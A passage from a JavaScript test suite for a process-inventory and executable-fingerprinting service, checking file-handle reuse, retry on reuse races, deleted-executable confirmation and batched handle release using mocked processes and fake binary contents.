    rig.reader.openExecutable = async (req, guard) => {
        const res = await origOpen(req, guard);
        const reuseKey = `${req.owner}:${res.inode}`;
        if (req.reuseHeld && seenByOwner.has(reuseKey)) {
            const prev = seenByOwner.get(reuseKey);
            return { ...res, handle: prev.handle, reusedHandle: true };
        }
        seenByOwner.set(reuseKey, res);
        return res;
    };
    alpha.spawn(110, { comm: 'sleep', exe: '/usr/bin/sleep', args: ['sleep', '0.2'] });
    rig.reader.setExecutable(110, { inode: 555, content: 'ELF-sleep-binary' });
    await rig.open();
    assert.equal(rig.reader.released.length, 0);
    const heldBefore111 = rig.inventory.sampler.fingerprints.stats().held;

    // Exit 110 and spawn 111 with the exact same file & owner using reuseHeld
    rig.proc.remove(110);
    await rig.tick(1000);
    alpha.spawn(111, { comm: 'sleep', exe: '/usr/bin/sleep', args: ['sleep', '0.2'] });
    rig.reader.setExecutable(111, { inode: 555, content: 'ELF-sleep-binary' });
    await rig.tick(1000);
    assert.equal(rig.reader.released.length, 0, 'reusedHandle churn must trigger zero release calls');

    // Now exit 111 and immediately resolveFile for exited pid 111 — must still succeed!
    assert.equal(rig.inventory.sampler.fingerprints.stats().held, heldBefore111, 'reusedHandle churn must not increase held handles');
    const snap = rig.of('started').find((r) => r.program.pid === 111)?.program;
    const fpRec = rig.of('fingerprint').find((r) => r.id.pid === 111);
    const sha256 = snap?.exe?.fingerprint?.sha256 || fpRec?.sha256;
    assert.ok(sha256, 'pid 111 must receive exe sha256');
    rig.proc.remove(111);
    await rig.tick(1000);
    const resolved = await rig.inventory.resolveFile({
        id: { pid: 111, start: snap.start, gen: snap.gen },
        which: 'exe',
        sha256,
    });
    assert.equal(resolved.ok, true, `exited reusedHandle resolveFile failed: ${JSON.stringify(resolved)}`);
    const chunks = [];
    for await (const ch of resolved.stream) chunks.push(ch);
    assert.equal(Buffer.concat(chunks).toString('utf8'), 'ELF-sleep-binary');

    // Advancing past holdMs triggers batched releaseMany (grouped per owner)
    await rig.tick(65_000);
    const totalReleased = releaseManyCalls.reduce((sum, batch) => sum + batch.length, 0);
    assert.ok(releaseManyCalls.length >= 1 && totalReleased === heldBefore111, 'expiry batches through releaseMany');
});

test('Slice-2 hardening (S2-H4): detailsReader retries openExecutable once with reuseHeld:false on null-reused race', async () => {
    const rig = await rigWithPolicy();
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    const origOpen = rig.reader.openExecutable;
    const reuseFlags = [];
    rig.reader.openExecutable = async (req, guard) => {
        if (req.pid === 120) reuseFlags.push(Boolean(req.reuseHeld));
        const res = await origOpen(req, guard);
        if (req.pid === 120 && reuseFlags.length === 1) {
            return { ...res, handle: null, reusedHandle: true };
        }
        return res;
    };
    alpha.spawn(120, { comm: 'sleep', exe: '/usr/bin/sleep', args: ['sleep', '0.5'] });
    rig.reader.setExecutable(120, { inode: 777, content: 'ELF-retry-binary' });
    await rig.open();
    assert.deepEqual(reuseFlags, [true, false], 'detailsReader must retry openExecutable once with reuseHeld:false');
    const fpRec = rig.of('fingerprint').find((r) => r.id.pid === 120);
    const snap = rig.of('snapshot').flatMap((r) => r.programs).find((p) => p.pid === 120);
    const sha256 = snap?.exe?.fingerprint?.sha256 || fpRec?.sha256;
    assert.equal(sha256, sha256Of('ELF-retry-binary'), 'pid 120 must finish with the real exe sha256');
});

test('Slice-2 review (S2-R5): shared handle is never passed to confirmDeleted when original holder exited', async () => {
    const rig = await rigWithPolicy();
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    const origOpen = rig.reader.openExecutable;
    const origRelease = rig.reader.release;
    const handleToPid = new Map();
    const seenByOwner = new Map();
    const confirmHandles = [];
    const releasedFresh = [];
    rig.reader.openExecutable = async (req, guard) => {
        const res = await origOpen(req, guard);
        const reuseKey = `${req.owner}:${res.inode}`;
        if (req.reuseHeld && seenByOwner.has(reuseKey)) {
            const prev = seenByOwner.get(reuseKey);
            return { ...res, handle: prev.handle, reusedHandle: true };
        }
        handleToPid.set(res.handle, req.pid);
        if (req.reuseHeld) seenByOwner.set(reuseKey, res);
        return res;
    };
    rig.reader.release = async (h) => {
        releasedFresh.push(h);
        return origRelease(h);
    };
    rig.reader.confirmDeleted = async (handle, linkText) => {
        confirmHandles.push({ handle, pid: handleToPid.get(handle), linkText });
        // Shared handle H1 belongs to exited pid 110, so real helper refuses confirmDeleted for pid 111
        if (handleToPid.get(handle) !== 111) {
            throw Object.assign(new Error('exited'), { code: 'exited' });
        }
        return true;
    };
    alpha.spawn(110, { comm: 'tool', exe: '/tmp/shared-tool', args: ['/tmp/shared-tool'] });
    rig.reader.setExecutable(110, { inode: 888, content: 'ELF-shared-tool' });
    await rig.open();
    // Spawn pid 111 sharing H1 (entry.shared === true), then remove pid 110 and mark pid 111 deleted
    alpha.spawn(111, { comm: 'tool', exe: '/tmp/shared-tool', args: ['/tmp/shared-tool'] });
    rig.reader.setExecutable(111, { inode: 888, content: 'ELF-shared-tool' });
    await rig.tick(1000);
    rig.proc.remove(110);
    await rig.tick(1000);
    rig.proc.update(111, { exe: '/tmp/shared-tool (deleted)' });
    // Advance past deepCheck 5s interval
    await rig.tick(5000);
    assert.equal(confirmHandles.length, 1, 'deepCheck must call confirmDeleted on pid 111 deleted exe');
    assert.equal(confirmHandles[0].pid, 111, 'confirmDeleted must use a freshly opened handle for pid 111, never shared H1 of pid 110');
    assert.ok(releasedFresh.includes(confirmHandles[0].handle), 'fresh handle opened for confirmDeleted must be released');
    const changed = rig.of('changed').find((r) => r.id.pid === 111 && r.what === 'executable');
    assert.ok(changed && changed.program.exe.deleted === true, 'pid 111 must emit exe.deleted: true');
});

test('Slice-2 review (S2-R6): eviction race on reusedHandle retries once with reuseHeld:false instead of emitting queue-full', async () => {
    const rig = await rigWithPolicy();
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    const origOpen = rig.reader.openExecutable;
    const seenByOwner = new Map();
    const reuseFlagsFor122 = [];
    rig.reader.openExecutable = async (req, guard) => {
        if (req.pid === 122) reuseFlagsFor122.push(Boolean(req.reuseHeld));
        const res = await origOpen(req, guard);
        const reuseKey = `${req.owner}:${res.inode}`;
        if (req.reuseHeld && seenByOwner.has(reuseKey)) {
            const prev = seenByOwner.get(reuseKey);
            seenByOwner.delete(reuseKey);
            return { ...res, handle: prev.handle, reusedHandle: true };
        }
        seenByOwner.set(reuseKey, res);
        return res;
    };
    // Fail hashing on 121 transiently so fingerprint cache stays empty and pins return to 0, then let H1 sweep/evict at 65s.
    alpha.spawn(121, { comm: 'sleep', exe: '/usr/bin/sleep', args: ['sleep', '0.5'] });
    rig.reader.setExecutable(121, { inode: 999, content: 'ELF-race-bin', failWith: 'timeout' });
    await rig.open();
    rig.proc.remove(121);
    await rig.tick(65_000);
    alpha.spawn(122, { comm: 'sleep', exe: '/usr/bin/sleep', args: ['sleep', '0.5'] });
    rig.reader.setExecutable(122, { inode: 999, content: 'ELF-race-bin' });
    await rig.tick(1000);
    assert.deepEqual(reuseFlagsFor122, [true, false], 'detailsReader must retry once with reuseHeld:false when reusedHandle misses heldByHandle');
    const fp122 = rig.of('fingerprint').filter((r) => r.id.pid === 122);
    assert.equal(fp122.length, 1);
    assert.equal(fp122[0].sha256, sha256Of('ELF-race-bin'), 'pid 122 must receive real sha256, never queue-full');
});

test('Slice-2 review (S2-R7): fingerprint service retries handles whose releaseMany chunk rejected on sweep', async () => {
    let clock = 0;
    const openHandles = new Set([10, 20]);
    let failHandle20Once = true;
    const svc = createFingerprintService({
        now: () => clock,
        limits: { holdMs: 60_000 },
        onDegraded: () => {},
        reader: {
            fingerprint: async () => ({ sha256: sha256Of('abc'), bytes: 3 }),
            release: async (h) => { openHandles.delete(h); },
            releaseMany: async (handles) => {
                if (failHandle20Once && handles.includes(20)) {
                    failHandle20Once = false;
                    for (const h of handles) if (h !== 20) openHandles.delete(h);
                    throw Object.assign(new Error('timeout'), { code: 'timeout', failedHandles: [20] });
                }
                for (const h of handles) openHandles.delete(h);
            },
        },
    });
    const waiter = { owner: 'repo/a', isCurrent: () => true, deliver: () => {} };
    svc.track({ info: { handle: 10, device: '1', inode: '1', size: 3, mtimeNs: '1', ctimeNs: '1' }, which: 'exe', waiter });
    svc.track({ info: { handle: 20, device: '1', inode: '2', size: 3, mtimeNs: '1', ctimeNs: '1' }, which: 'exe', waiter });
    await settle();
    clock = 61_000;
    svc.sweep();
    await settle();
    assert.deepEqual([...openHandles], [20], 'handle 10 released while failed handle 20 remains open after partial releaseMany failure');
    clock = 62_000;
    svc.sweep();
    await settle();
    assert.equal(openHandles.size, 0, 'subsequent sweep must retry handle 20 and leave zero un-released handles');
});
